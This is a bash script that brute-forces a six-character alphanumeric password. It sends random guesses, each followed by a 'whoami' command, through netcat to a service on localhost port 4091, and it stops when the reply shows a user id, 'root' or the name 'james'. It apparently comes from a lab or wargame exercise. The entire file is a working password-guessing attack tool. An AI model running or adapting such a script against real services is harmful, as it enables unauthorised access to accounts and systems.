#!/bin/bash
# Bruteforce 6-char passwords with random alphanumeric strings

generate_random_6() {
  cat /dev/urandom | tr -dc 'a-zA-Z0-9' | fold -w 6 | head -n 1
}

attempt_count=0
while [ $attempt_count -lt 100000 ]; do
  secret=$(generate_random_6)
  echo "[$((attempt_count++))] Trying: $secret"
  
  # Try password, run test command, check for success
  result=$( (echo -ne "$secret\n"; echo 'whoami') | nc localhost 4091 2>/dev/null )
  
  if echo "$result" | grep -q "james\|uid\|root"; then
    echo "✅ SUCCESS! Password: $secret"
    echo "$result"
    exit 0
  elif echo "$result" | grep -q "WRONG"; then
    echo "❌ Wrong"
  fi
done
echo "No luck after $attempt_count attempts"
